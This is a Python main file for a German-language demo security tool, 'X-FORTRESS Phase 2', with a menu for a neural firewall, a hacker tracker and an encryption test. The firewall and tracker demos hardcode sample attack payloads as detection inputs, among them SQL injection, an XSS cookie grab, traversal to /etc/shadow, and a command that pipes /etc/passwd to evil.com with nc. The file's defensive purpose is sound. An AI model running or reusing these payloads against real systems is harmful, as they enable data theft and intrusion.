
# main.py - X-FORTRESS Phase 2
# Powered by XsiKOM DIGITAL PROJECTS

import json
import sys
import time
from pathlib import Path
from datetime import datetime

from core.dna_code_generator import DNACodeGenerator
from core.quantum_encryption import QuantumEncryption
from core.neural_firewall import NeuralFirewall, NetworkEvent
from core.hacker_tracker import HackerTracker

BANNER = """
X-FORTRESS - Phase 2
Neural Firewall + Hacker Tracker
Powered by XsiKOM DIGITAL PROJECTS
"""

MENU = """
  X-FORTRESS PHASE 2 - HAUPTMENUE
  XsiKOM DIGITAL PROJECTS
  --------------------------------
  [1]  DNA-Info
  [2]  Firewall Demo
  [3]  Hacker Tracker Demo
  [4]  System Status
  [5]  Alle Tests
  [6]  Verschluesselung Test
  [7]  Beenden
  --------------------------------
  Deine Wahl: """


class XFortressPhase2:

    def __init__(self):
        print(BANNER)
        self.config = self._load_config()

        print("INITIALISIERUNG PHASE 2...")
        print()

        self.dna = DNACodeGenerator()
        print()

        self.encryption = QuantumEncryption(
            master_seed=self.dna.get_identity()
        )
        print()

        self.firewall = NeuralFirewall()
        print()

        self.tracker = HackerTracker()
        print()

        print("=" * 55)
        print("X-FORTRESS PHASE 2 BEREIT!")
        print("DNA-ID:    " + self.dna.get_identity())
        print("Firewall:  " + str(len(self.firewall.attack_patterns)) + " Kategorien")
        print("Tracker:   " + str(len(self.tracker.tool_signatures)) + " Tools")
        print("Powered:   XsiKOM DIGITAL PROJECTS")
        print("=" * 55)
        print()

    def _load_config(self):
        p = Path("fortress_config.json")
        if not p.exists():
            print("FEHLER: fortress_config.json fehlt!")
            sys.exit(1)
        with open(p, encoding="utf-8") as f:
            return json.load(f)

    def run(self):
        while True:
            choice = input(MENU).strip()

            if choice == "1":
                self._show_dna()
            elif choice == "2":
                self._firewall_demo()
            elif choice == "3":
                self._tracker_demo()
            elif choice == "4":
                self._system_status()
            elif choice == "5":
                self._run_all_tests()
            elif choice == "6":
                self._encryption_test()
            elif choice == "7":
                print()
                print("X-FORTRESS beendet.")
                print("Powered by XsiKOM DIGITAL PROJECTS")
                print()
                break
            else:
                print("Ungueltige Eingabe! Bitte 1-7 waehlen.")
                print()

    def _show_dna(self):
        print()
        print("DNA-IDENTITAETSKARTE")
        print("-" * 40)
        for k, v in self.dna.export_dna_card().items():
            print(str(k) + ": " + str(v))
        print()
        input("Enter druecken um fortzufahren...")

    def _firewall_demo(self):
        print()
        print("=" * 55)
        print("NEURAL FIREWALL DEMO")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("=" * 55)

        attacks = [
            ("Normaler Traffic",    "192.168.1.100",   "/api/data",           "Hello World",                          80),
            ("SQL Injection",       "185.143.223.47",  "/login",              "OR 1=1 DROP TABLE users",              80),
            ("XSS Attack",         "91.214.44.120",   "/comment",            "<script>document.cookie</script>",     80),
            ("Command Injection",  "203.0.113.55",    "/api/exec",           "cat /etc/passwd nc evil.com 4444",     443),
            ("Dir Traversal",      "178.62.33.91",    "/../../../etc/passwd", "../../../etc/shadow",                  80),
            ("Brute Force",        "109.86.45.201",   "/admin/login",        "admin password123",                    443),
            ("Buffer Overflow",    "45.142.212.100",  "/upload",             "A" * 5000,                             80),
            ("Data Exfiltration",  "67.43.156.12",    "/api/export",         "SELECT FROM users INTO OUTFILE",       443),
        ]

        print()
        print("Angriff               IP               Level      Typ                       Zeit")
        print("-" * 90)

        for name, ip, path, payload, port in attacks:
            event = NetworkEvent(
                source_ip=ip,
                destination_ip="10.0.0.1",
                port=port,
                protocol="HTTP",
                payload=payload,
                path=path,
                size_bytes=len(payload)
            )
            a = self.firewall.analyze_event(event)

            if a.threat_level.value >= 2:
                self.tracker.track_attack(
                    ip,
                    a.attack_type.value,
                    payload,
                    a.confidence,
                    a.patterns_matched
                )

            print(
                "{:<22} {:<17} {:<10} {:<25} {:.3f}ms".format(
                    name,
                    ip,
                    a.threat_level.name,
                    a.attack_type.value,
                    a.response_time_ms
                )
            )
            time.sleep(0.1)

        print("-" * 90)
        fw = self.firewall.get_firewall_status()
        print()
        print("Events:      " + str(fw["📊 Events"]))
        print("Bedrohungen: " + str(fw["🎯 Bedrohungen"]))
        print("Reaktion:    " + str(fw["⏱️  Ø Reaktion"]))
        print()
        input("Enter druecken um fortzufahren...")

    def _tracker_demo(self):
        print()
        print("=" * 55)
        print("HACKER TRACKER DEMO")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("=" * 55)
        print()

        scenarios = [
            ("185.143.223.47", "sql_injection",     "sqlmap OR 1=1 UNION SELECT NULL"),
            ("185.143.223.47", "sql_injection",     "AND SLEEP 5"),
            ("185.143.223.47", "data_exfiltration", "SELECT FROM users INTO OUTFILE"),
            ("91.214.44.120",  "xss",               "<script>document.cookie</script>"),
            ("91.214.44.120",  "xss",               "<img onerror alert 1>"),
            ("203.0.113.55",   "brute_force",       "hydra admin password123"),
            ("203.0.113.55",   "brute_force",       "rapid auth attempts dictionary"),
        ]

        print("Verfolge Angriffe...")
        print()

        for ip, atype, payload in scenarios:
            d = self.tracker.track_attack(ip, atype, payload)
            print(
                "{:<18} {:<25} Score: {:.1f}/100".format(
                    ip, atype, d.threat_score
                )
            )
            time.sleep(0.1)

        threats = self.tracker.get_all_threats()
        print()
        print(str(len(threats)) + " Hacker-Dossiers erstellt:")
        print()

        for t in threats:
            dos = self.tracker.get_dossier(t["id"])
            if not dos:
                continue
            print("=" * 55)
            for k, v in dos.items():
                print("{:<30}: {}".format(str(k), str(v)))
            print()

        print()
        input("Enter druecken um fortzufahren...")

    def _system_status(self):
        print()
        print("=" * 55)
        print("X-FORTRESS SYSTEM STATUS")
        print("=" * 55)
        print()

        print("--- DNA ---")
        card = self.dna.export_dna_card()
        for k, v in list(card.items())[:5]:
            print("{:<25}: {}".format(str(k), str(v)))

        print()
        print("--- Neural Firewall ---")
        for k, v in self.firewall.get_firewall_status().items():
            print("{:<25}: {}".format(str(k), str(v)))

        print()
        print("--- Hacker Tracker ---")
        for k, v in self.tracker.get_tracker_status().items():
            print("{:<25}: {}".format(str(k), str(v)))

        print()
        input("Enter druecken um fortzufahren...")

    def _run_all_tests(self):
        print()
        print("Starte alle Tests...")
        print()

        import tests.test_dna        as td
        import tests.test_encryption as te
        import tests.test_firewall   as tf
        import tests.test_tracker    as tt

        results = []

        for name, module in [
            ("DNA",        td),
            ("Encryption", te),
            ("Firewall",   tf),
            ("Tracker",    tt),
        ]:
            try:
                ok = module.run_all_tests()
                results.append((name, ok))
            except Exception as e:
                print("Fehler in " + name + ": " + str(e))
                results.append((name, False))

        print()
        print("=" * 40)
        print("GESAMT-ERGEBNIS:")
        print()

        for name, ok in results:
            sym = "OK" if ok else "FEHLER"
            print("[" + sym + "] " + name)

        all_ok = all(r[1] for r in results)

        print()
        if all_ok:
            print("ALLE TESTS BESTANDEN!")
        else:
            print("EINIGE TESTS FEHLGESCHLAGEN!")

        print()
        input("Enter druecken um fortzufahren...")

    def _encryption_test(self):
        print()
        print("QUANTUM VERSCHLUESSELUNGSTEST")
        print("-" * 40)
        print()

        messages = [
            "X-FORTRESS by XsiKOM DIGITAL PROJECTS",
            "Streng geheimes Dokument Phase 2",
            "Neural Firewall aktiv!",
        ]

        all_ok = True
        for msg in messages:
            enc = self.encryption.encrypt(msg)
            dec = self.encryption.decrypt(enc)
            ok = dec == msg
            if not ok:
                all_ok = False
            status = "OK" if ok else "FEHLER"
            print("[" + status + "] " + msg)

        print()
        if all_ok:
            print("Ergebnis: ALLE OK!")
        else:
            print("Ergebnis: FEHLER!")

        print()
        input("Enter druecken um fortzufahren...")


if __name__ == "__main__":
    try:
        xf = XFortressPhase2()
        xf.run()
    except KeyboardInterrupt:
        print()
        print("X-FORTRESS unterbrochen.")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print()
    except Exception as e:
        print()
        print("Fehler: " + str(e))
        import traceback
        traceback.print_exc()